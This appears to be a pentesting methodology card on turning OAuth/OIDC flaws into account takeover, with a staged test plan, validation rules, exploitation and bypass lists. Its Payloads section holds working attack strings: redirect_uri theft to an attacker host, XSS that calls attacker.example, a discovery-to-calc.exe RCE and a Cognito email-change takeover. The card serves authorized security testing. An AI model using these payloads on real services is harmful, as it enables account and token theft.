# OAuth to Account Takeover

`pentesting-web/oauth-to-account-takeover.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/oauth-to-account-takeover.md)

> Flaws in OAuth 2.0 / OIDC flows (redirect_uri, state, PKCE, token binding, provider trust) let an attacker steal authorization codes/tokens or inject their own identity to take over victim accounts.

## Fire when you see (fingerprints)
- Authorization request URLs with response_type=code/token, client_id=, redirect_uri=, scope=, state=
- redirect_uri / client_uri / policy_uri / tos_uri / initiate_login_uri parameters
- /.well-known/openid-configuration or /.well-known/oauth-authorization-server discovery documents
- OAuth callback pages consuming error, error_description, message, description, state params
- state parameter that is static, missing, predictable, or base64(JSON)
- code_challenge / code_challenge_method=S256 (PKCE) present on authorize request
- Next-Action / Bearer id_token / access_token issued post-login; tokens appearing in URL query or #fragment
- registration_endpoint present; token_endpoint_auth_methods_supported contains none
- Login with Microsoft/Google/Facebook/GitHub buttons; next-auth / MSAL in JS bundle
- ssoAuthentication / session-bootstrap routes accepting username/email/userId with no IdP assertion
- response_mode=query|fragment|form_post|web_message; prompt=none accepted
- DPoP header or cnf.jkt / cnf."x5t#S256" claims (sender-constrained tokens)
- AWS Cognito access tokens (aws cognito-idp), client_secret embedded in APK/SPA/Electron bundle


## Test Plan
> Senior-tester execution order for OAuth/OIDC → account takeover. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a live OAuth surface — authorize URL with `response_type`/`client_id`/`redirect_uri`/`state`, a `/.well-known/openid-configuration`, an OAuth callback page, or a username-only SSO/session-bootstrap route (Fire-when-you-see) · *expect:* at least one is reachable · *→* pass: P1 · fail: class not present, stop.
- [P0.2] controlled accounts only: two accounts you own — attacker A and victim B — plus an attacker callback host you control; proxy on; capture clean success+failure callbacks (full redirect URL + rendered HTML) as baseline.

**P1 · Surface mapping**
- [P1.1] authorize endpoint + its `redirect_uri`/`returnTo`/`RelayState` allowlist, and `state`/`code_challenge` presence.
- [P1.2] callback page(s) consuming `error`/`error_description`/`message`/`state`; token endpoint (code redemption, `scope`, client auth method).
- [P1.3] trust-bridge surfaces — username/email/userId SSO routes with no IdP assertion; `registration_endpoint`/DCR; `client_secret` in SPA/APK/Electron bundle.

**P2 · Detection probes**
- [P2.1] *do:* tamper `redirect_uri` — lookalike host, subpath, `@`/`#`/backslash/IDN, directory `/oauth/../` (Bypasses) · *expect:* IdP still issues `code` to a non-registered destination · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* remove/mutate `state` in the response (and drop it from the authorize request) · *expect:* client still accepts the code — state is optional/unvalidated · *→* pass: P3 (CSRF-linking path) · fail: P2.3.
- [P2.3] *do:* PKCE downgrade — record the S256 flow, replay with `code_challenge` removed · *expect:* AS issues a non-PKCE code the client still accepts · *→* pass: P3 · fail: P2.4.
- [P2.4] *do:* code binding — replay a captured code (reuse, after 5-10 min, two parallel /token calls) and send an A-minted code to B's /token · *expect:* code reused / long-lived / accepted cross-client (no audience binding) · *→* pass: P3 · fail: next angle.

**P3 · Confirmation**
- [P3.1] *do:* run the full A→IdP→attacker-callback flow once with the winning P2 primitive — victim B approves, observe where `code`/token lands · *expect:* B's `code`/token is deterministically delivered to your attacker host (or the client accepts the swapped/stateless code) · *→* pass: P4.

**P4 · Exploitation ladder** (stop at one-record proof)
- [P4.1] *do:* redeem B's leaked code at /token (+ `redirect_uri`/`client_id`), call one profile/resource endpoint · *expect:* B's data returned → code-theft ATO · *→* pass: P5. *floor:* your own victim B only; pull ONE record, redact PII, stop.
- [P4.2] *do:* account-linking CSRF — complete A's flow, withhold the final `?code=` request, force B's browser to replay it (missing-state path) · *expect:* B's app account linked to A's IdP identity; A signs in as B · *→* pass: P5. *floor:* demonstrate on your own B; never coerce a real user's browser.
- [P4.3] *do:* token leak on an allowlisted first-party subpath — place token in URL/blob, read via attacker JS, replay at a privileged endpoint (FXAuth-style, Exploitation) · *expect:* an access token recovered client-side (a critical deviation under the Auth-Code grant) · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] *do:* scope upgrade — inject/raise `scope` in the POST /token body · *expect:* issued token carries a higher scope than the code was granted (verify via introspection / JWT `scope`) · *→* ceiling rises to that scope.
- [P5.2] *do:* extract `client_secret` from the public client, then mint access/refresh tokens independently (Payloads) · *expect:* valid token outside the browser flow → persistent access · *→* ceiling: durable ATO.
- [P5.3] *do:* chain a sibling class — referrer open-redirect + `response_type=id_token,code&prompt=none` leaks the fragment to attacker (open-redirect.md); reflected `error_description` → trusted-origin HTML-injection phishing (referer-header-and-referrer-policy.md); Cognito `update-user-attributes` email change → ATO · *expect:* the named pivot fires · *→* ceiling = the chained outcome. *floor:* Cognito/email change on your own account; phishing PoC rendered to yourself only.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture the full authorize + callback + /token req/resp, the single tampered variable (redirect_uri/state/code_challenge/scope), before/after account state proving the takeover, and the one redacted victim record — raw HTTP + HAR + screenshot. Run the 8-gate. Severity = demonstrated ceiling (code theft / account-link / full-API token), not imagined. Remember: a validly-signed token does not make username-only SSO safe (Notes).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (exact redirect_uri match, enforced one-time state, PKCE required, audience-bound codes) with evidence ref to this card's results and engagement memory — refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** on two operator-owned accounts (attacker A + victim B), the winning primitive replayed clean deterministically delivers B's `code`/token to the attacker-controlled host OR links/logs A into B's account — proven by ONE read of B's data (or B's session) that A could not reach from an A-own baseline, with a LOGGED-OUT / clean-session negative control that is denied. The finder's "I took it over" is not the signal.
- **Success shapes:** `redirect_uri` tamper → IdP issues B's `code` to a non-registered host → `/token` returns B's profile; missing/unvalidated `state` → account-link CSRF (A signs in as B); PKCE downgrade (strip `code_challenge`) → non-PKCE code accepted in B's pending callback; token-leak on an allowlisted subpath (FXAuth `blob`/`token` in URL) read by attacker JS → replay at a privileged endpoint; username-only SSO / frontend-only gate → unauth handler signs a session for an attacker-chosen `username`/`userId`, the UNALTERED token replays as that identity (the app signs it — not a JWT forge); code-not-bound-to-client (A's code at B's `/token`) → token issued; scope upgrade in the `/token` body → higher `scope` in the issued token (introspection/JWT); extracted `client_secret` → independent mint; Cognito `update-user-attributes` email change → ATO; discovery `authorization_endpoint` → OS-handler exec (CVE-2025-6514) → benign OOB/`id`.
- **Benign proof (floor):** your own A and B only; capture one redacted B record (or the identity-crossover) then stop; never coerce a real user's browser; Cognito/email-change and reset on your own account; discovery-RCE proven with one benign OOB token or read-only `id`, no persistence.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — pre-auth/code-theft takeover of another principal (full ATO) or discovery→RCE; a bare open `redirect_uri` with no code delivered, or missing-`state` with no link landed, is the primitive not the ATO → band down.
- **Fallback:** OOB is the clean oracle for the discovery-RCE rung; the identity-crossover + logged-out negative control is deterministic elsewhere; where scope/claim trust is role-nuanced, a judge grounded in the per-role access map + threat model (three-way verdict).

**Dedup:** mixed · key = per-input for a per-flow flaw (authorize/callback/`/token` endpoint × the tampered param — `redirect_uri`/`state`/`code_challenge`/`scope`), collapse-by-root-cause for a systemic missing-server-side-validation issuance (frontend-only / username-only SSO → one identity-boundary fix + count of reachable identities) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Trigger success and failure OAuth callbacks; capture full redirect URL plus rendered HTML
- Tamper redirect_uri with lookalike hosts, subpaths, IDN, open-redirect chains and compare whether IdP still delivers code
- Remove or mutate the state value in the response and check if the client still accepts the code
- Decode opaque state as base64 / url-safe base64 and inspect for PII or server-side app state
- Record a normal authorize request, confirm code_challenge_method=S256, then retry with code_challenge removed to see if a non-PKCE code is issued
- Replay a captured code (sequential reuse, after 5-10 min, and two parallel token requests) to test lifetime/single-use/race
- Send a code minted for app A to app B's /token endpoint to test client/audience binding
- curl /.well-known/oauth-authorization-server for registration_endpoint and auth method none
- Call SSO/session-bootstrap routes directly with no cookies/token and substitute another valid username/userId
- Fetch JS bundle before SSO redirect; patch MSAL getAllAccounts() check and replay underlying APIs with no/garbage bearer token
- For refresh tokens: redeem RT1, check for rotated RT2, redeem RT1 again (should fail), then RT2 (reuse detection should revoke family)
- For DPoP/mTLS: downgrade to Authorization: Bearer, replay old/other-method proofs, use mismatched key, drop ath, test every API host


## Exploitation
- Open/weak redirect_uri validation: craft authorize URL with attacker callback, victim approves, IdP delivers victim code to attacker who redeems it
- Token leakage on allowlisted first-party domains with attacker-controlled subpaths (FXAuth etoken/blob/token in URL read by attacker JS, replayed at privileged endpoints)
- XSS via redirect URL reflected in post-auth response
- OAuth callback error page: reflect error_description into HTML for trusted-origin phishing / HTML injection
- CSRF via missing/unvalidated state: attacker completes own flow, drops final code request, forces victim browser to replay it -> victim account linked to attacker IdP identity
- PKCE downgrade: strip code_challenge so issued code is not verifier-bound, inject into victim's pending callback
- Multi-provider mix-up / cross-provider confusion via provider-agnostic state/nonce/PKCE cookies
- Pre-account-takeover: pre-create account with victim email (no verification) so later SSO links into attacker account
- client_secret extraction from public clients (APK/IPA/SPA/Electron) then independent /token redemption; client_secret bruteforce
- Code/token leakage via Referer, document.referrer, location.href, telemetry/postMessage confused-deputy SDKs
- Access token in browser history / localStorage / JS state turns low bugs (CSP bypass, DOM XSS) into API takeover
- Username-only SSO bridge: unauth handler signs app session for attacker-chosen username/email/userId
- Frontend-only SSO gate: patch JS + inject localStorage identity when backend never validates bearer token server-side
- Everlasting / replayable authorization code and tokens not bound to client (authorization-code swap to first-party token)
- Open Dynamic Client Registration + PKCE: register attacker callback as legit client, then harvest victim codes
- SSRF via DCR parameters logo_uri / jwks_uri / sector_identifier_uri / request_uris (RFC7591)
- OAuth discovery as RCE: attacker-controlled authorization_endpoint passed to OS URL handler (CVE-2025-6514, mcp-remote)
- AWS Cognito token with update-user-attributes permission to change victim email -> ATO
- Abusing other apps' tokens (token not checked against app ID) / Client Confusion in Implicit Flow
- Mutable claims: RP trusts unverified/mutable email instead of iss+sub
- Redirect scheme hijacking on mobile custom URI schemes; ROPC flow 2FA bypass; clickjacking consent dialogs; response_mode / prompt=none abuse


## Escalation
- Stolen code + extracted client_secret or weak client binding -> mint access/refresh tokens independently and persist access
- Reflected error_description HTML injection -> trusted-origin phishing of entire failure page
- Account-linking CSRF -> persistent attacker IdP identity attached to victim local account, attacker signs in via that link
- Leaked access/refresh token -> full API takeover; Cognito email change -> cross-account takeover
- Username-only SSO bypass + exposed user directory -> arbitrary account impersonation; add BOLA via body/query userId
- OAuth discovery RCE -> OS command execution in user context before any interaction


## Bypasses
- redirect_uri host checks: evilmatch.com, match.com.evil.com, match.com.mx, matchAmatch.com, evil.com#match.com, match.com@evil.com
- IDN homograph: validation on punycode (xn--) but browser redirects to Unicode attacker domain
- Directory constraint /oauth/* bypassed with /oauth/../anything (no normalization)
- Wildcard subdomain *.example.com satisfied via dangling DNS / S3 subdomain takeover
- WAF event-handler blocklist bypass with Safari onpagereveal and other browser-specific events
- PKCE bypass when attacker owns full client lifecycle (self-generated code_challenge via Dynamic Client Registration)
- Non-HTTPS http:// callback allows network interception of code


## Payloads
```
https://socialmedia.com/auth?response_type=code&client_id=X&redirect_uri=https://attacker.tld/callback&scope=readPosts&state=abc
https://app.victim.com/login?redirectUrl=https://app.victim.com/dashboard</script><h1>test</h1>
<body onpagereveal=open("https://attacker.example")>
https://accountscenter.facebook.com/profiles/<VID>/name/?auth_flow=reauth&blob=<BLOB>&token=<TOKEN>
POST /token ... client_secret=[bruteforce] with code&redirect_uri&grant_type=authorization_code&client_id
grant_type=refresh_token&refresh_token=<RT1>&client_id=<CLIENT_ID>
POST /register {"redirect_uris":["https://attacker.com/callback"]}
discovery JSON {"authorization_endpoint":"file:/c:/windows/system32/calc.exe"}
curl -X POST $BASE/api/home/ssoAuthentication -d '{"username":"<candidate>"}' then replay JWT at /api/user/profile
aws cognito-idp update-user-attributes --access-token ... --user-attributes Name=email,Value=imaginary@flickr.com
response_mode=web_message -> window.opener.postMessage({"code":...})
```


## Tools
- Burp Suite / Repeater / Intruder / turbo intruder
- jq, curl
- aws cognito-idp CLI
- NCC Group clickjacking-poc generator
- APK/IPA unpackers and string grep for client_secret


## Notes
- Authorization Code grant guarantees access tokens never reach the browser; any client-side token leak is a critical deviation
- Correct fix binds identity to iss+sub (not email/username), validates ID token signature/iss/aud/exp/nonce, and binds each transaction to provider/issuer/client/redirect/state/nonce/PKCE consumed once
- A validly-signed HS256/RS256 token does not make username-only SSO safe - the app itself signs the attacker's chosen identity
- email_verified=true is the only signal the provider verified mailbox control
- PKCE protects against third-party code interception, not against a malicious registered client


## Related
- referer-header-and-referrer-policy.md
- race-condition.md (refresh token races, OAuth provider races)
- 2fa-bypass.md (credentials minted while MFA pending)
- clickjacking.md
- spring-actuators.md
- AWS Cognito unauthenticated enum (cloud.hacktricks)
- Hidden OAuth attack vectors (PortSwigger)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Scope Upgrade Attack — entirely absent from the card. The raw describes an AS that implicitly trusts a non-RFC `scope` parameter in the Access Token Request, letting a malicious client upgrade a code's privileges to a higher scope before the resource server validates (JWT sig+scope, or introspection for opaque tokens). Card should add a bullet: test injecting/raising `scope` in the POST /token request.
- ATO via referrer-based open redirect with response_type=id_token,code (voorivex 'non-happy path'). The card only has generic 'Referer/document.referrer/location.href' leakage. The decisive mechanic is missing: opening the Google flow with `response_type=id_token,code&prompt=none` so the attacker site stays in the Referer, the 30x redirect to redirect_uri preserves that referrer, the victim site's referrer-based open redirect bounces back to attacker, and because response_type includes id_token,code the URL fragment carries the auth response to the attacker. Card should add this as a distinct chain.
- 'Two links & cookie' RU-cookie trick — absent. Attacker sets returnUrl/RU cookie in one tab (closing before the grant warning), then opens a second tab without a visible returnUrl so the consent prompt omits the attacker host while the cookie still redirects the token to the attacker. A distinct consent-bypass primitive worth one bullet.
